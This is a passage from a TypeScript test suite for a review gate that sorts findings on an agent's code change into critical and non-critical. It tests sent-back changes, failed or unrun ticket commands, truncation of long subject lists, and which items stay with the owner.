      const [found, ...more] = criticalFindings({ ...facts, takenBack });
      expect([found?.rule, found?.kind, more]).toStrictEqual([rule, "owner", []]);
      expect(found?.reason ?? "").toMatch(reason);
    }
  });

  // Why: the owner's remark is for the agent and the next review. Only a yes that covers it settles it.
  it("a change that was sent back asks its owner only without a review's yes to their words, or when they want to see it", () => {
    const said = (sentBack: CriticalGateFacts["sentBack"], ...findings: CriticalGateFacts["findings"]) =>
      criticalFindings({ ...facts, sentBack, findings }).map(({ rule }) => rule);
    expect(said("read")).toStrictEqual([]);
    expect(said("unread")).toStrictEqual(["sent_back"]);
    expect(said("look")).toStrictEqual(["look_again"]);
    expect(said("read", finding("O9", "unfavourable", "not_the_ticket"))).toStrictEqual([
      "sent_back",
      "review_objection",
    ]);
    expect(said("read", finding("O9", "abstention", "joined"))).toStrictEqual(["sent_back", "missing_review"]);
  });

  // Why: the owner's own remark, and what a review says or leaves out about it, don't make a change hard to undo.
  it("a change is not critical only because its owner sent it back", () => {
    const calls = (...rules: string[]) =>
      callsCritical(rules.map((rule) => ({ rule, subjects: rule === "review_objection" ? ["not_the_ticket"] : [] })));
    for (const asks of ["sent_back", "look_again"]) {
      expect(calls(asks)).toBe(false);
      expect(calls(asks, "missing_review")).toBe(false);
      expect(calls(asks, "review_objection")).toBe(false);
      for (const rule of ["taken_back", "stored_data", "later"]) expect(calls(asks, rule), rule).toBe(true);
      expect(
        callsCritical([
          { rule: asks, subjects: [] },
          { rule: "review_objection", subjects: ["hard_to_undo"] },
        ]),
      ).toBe(true);
    }
    expect([calls(), calls("missing_review"), calls("review_objection")]).toStrictEqual([false, true, true]);
  });

  // Why: a program approves on its own what is not critical, and only the checks on GitHub would then stop a failure.
  it("a command of the ticket that did not pass is critical, and one that passed is not", () => {
    const exited = (exitCode: number) => ({ variant: "exited", exitCode }) as const;
    const passed = { command: "pnpm passed", end: exited(0) };
    expect(criticalFindings({ ...facts, commands: [passed] })).toStrictEqual([]);
    const [hit, ...others] = criticalFindings({
      ...facts,
      commands: [
        passed,
        { command: "pnpm failed", end: exited(1) },
        { command: "pnpm slow", end: { variant: "not_finished", reason: "time_limit" } },
        { command: "pnpm forgotten" },
      ],
    });
    expect(others).toStrictEqual([]);
    expect(hit?.rule).toBe("ticket_command");
    expect(hit?.reason ?? "").toMatch(/did not pass/);
    expect(hit?.subjects).toStrictEqual([
      "FAILED with exit code 1: pnpm failed",
      "NOT FINISHED: pnpm slow",
      "NOT RUN: pnpm forgotten",
    ]);
    const [long] = criticalFindings({ ...facts, commands: [{ command: `pnpm ${"x".repeat(60_000)}` }] });
    expect(long?.subjects[0] ?? "").toMatch(/^NOT RUN: pnpm x{195}\.\.\.$/);
    const [unread] = criticalFindings({ ...facts, commands: "unreadable" });
    expect(unread?.rule).toBe("ticket_command");
    expect(unread?.reason ?? "").toMatch(/could not be read/);
  });

  // Why: a remark and an unrelated finding need different instructions on the same card.
  it("the conversation warning covers only the owner's input", () => {
    const hits = criticalFindings({
      ...facts,
      answered: ["question"],
      findings: [finding("O6", "steer_unresolved", "remark"), finding("O8", "out_of_scope_justified", "x.ts")],
    });
    expect(hits.map(({ reason, subjects }) => [reason, ...subjects])).toStrictEqual([
      ["Use factory talk to check that the change follows your remarks and answers.", "steer_unresolved: remark"],
      ["The gate found something that is still open.", "out_of_scope_justified: x.ts"],
    ]);
  });

  // Why: the wire takes 50 subjects, and the owner must still see that there are more.
  it("a long list is cut and keeps its count", () => {
    const files = Array.from({ length: 60 }, (_, index) => added(`migrations/${index}`));
    const [hit] = criticalChange(files);
    expect([hit?.subjects.length, hit?.subjectCount]).toStrictEqual([50, 60]);
  });

  // Why: finding something irreversible does not by itself establish an open choice.
  it("only owner choices and private publication stay with the owner", () => {
    const hits = [
      ...criticalChange([added("data.sql")], ["data.sql"], { headRevision: "first", paths: [] }),
      ...criticalFindings({
        ...facts,
        ticketNamed: ["title"],
        sentBack: "unread",
        takenBack: true,
        unanswered: ["ask"],
        answered: ["done"],
        commands: "unreadable",
        findings: [finding("O9", "abstention"), finding("O9", "unfavourable"), finding("O8", "new")],
      }),
    ];
    expect(hits.map(({ rule, kind }) => [rule, kind])).toStrictEqual([
      ["changed_after_red_check", "check"],
      ["stored_data", "check"],
      ["project_path", "check"],
      ["private_text", "owner"],
      ["taken_back", "owner"],
      ["sent_back", "owner"],
      ["open_question", "owner"],
      ["ticket_command", "check"],
      ["missing_review", "check"],
      ["review_objection", "check"],
      ["owner_answer", "check"],
      ["open_finding", "check"],
    ]);
  });
});
